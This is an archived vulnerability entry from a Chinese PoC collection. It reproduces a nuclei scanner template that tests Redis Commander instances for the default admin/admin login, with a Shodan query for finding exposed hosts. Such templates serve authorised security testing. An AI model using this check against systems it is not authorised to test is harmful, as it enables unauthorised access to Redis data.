---
title: 'redis-commander-default-login: Redis Commander - Default Login'
cve: ''
severity: 高危
type: ''
vendor: redis
product: Redis Commander
published: '2025-12-02'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/redis/redis-commander-default-login.yaml
biupoc_url: https://poc.biu.life/ti/NLs7iOJfbOXH1CrxJBKr_D1dKPdXBqwj0MkL6QBLemCnYZGeGFZ7JU16ohdWLpOel_I0QB1OtPx1JCulqGddrXIzez_ScMY
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/redis/redis-commander-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/redis-commander-default-login_28234
- https://s4e.io/tools/redis-commander-default-login-scanner
- https://github.com/joeferner/redis-commander
- https://github.com/joeferner/redis-commander/blob/master/docs/security_checks.md
- https://app.unpkg.com/redis-commander@0.9.0/files/docs/configuration.md
- https://github.com/projectdiscovery/nuclei-templates/releases
---

# redis-commander-default-login: Redis Commander - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NLs7iOJfbOXH1CrxJBKr_D1dKPdXBqwj0MkL6QBLemCnYZGeGFZ7JU16ohdWLpOel_I0QB1OtPx1JCulqGddrXIzez_ScMY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Redis Commander
- **收录日期**：2025-12-02
- **PoC 状态**：Public

## 描述

Redis Commander Default Login credentials were discovered.

## PoC

```yaml
id: redis-commander-default-login

info:
  name: Redis Commander - Default Login
  author: DhiyaneshDK
  severity: high
  description: |
    Redis Commander Default Login credentials were discovered.
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Redis Commander"
  tags: default-login,redis,vuln

variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        POST /signin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"bearerToken":'
          - '"queryToken":'
          - '"ok":true'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c0a9d85c73b51abe39d6c7fdf0dfad854f3351144096d1f7e9b4a447a50db0f702200ab860701e95f2ed0f8d6edb64e1d50e330b66f5a4ba5bb71938b58de6505a98:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_redis-commander-default-login-redis-commander-default-login.yaml`](../../pocs/2025/2025_redis-commander-default-login-redis-commander-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/redis/redis-commander-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/redis-commander-default-login_28234
- https://s4e.io/tools/redis-commander-default-login-scanner
- https://github.com/joeferner/redis-commander
- https://github.com/joeferner/redis-commander/blob/master/docs/security_checks.md
- https://app.unpkg.com/redis-commander@0.9.0/files/docs/configuration.md
- https://github.com/projectdiscovery/nuclei-templates/releases
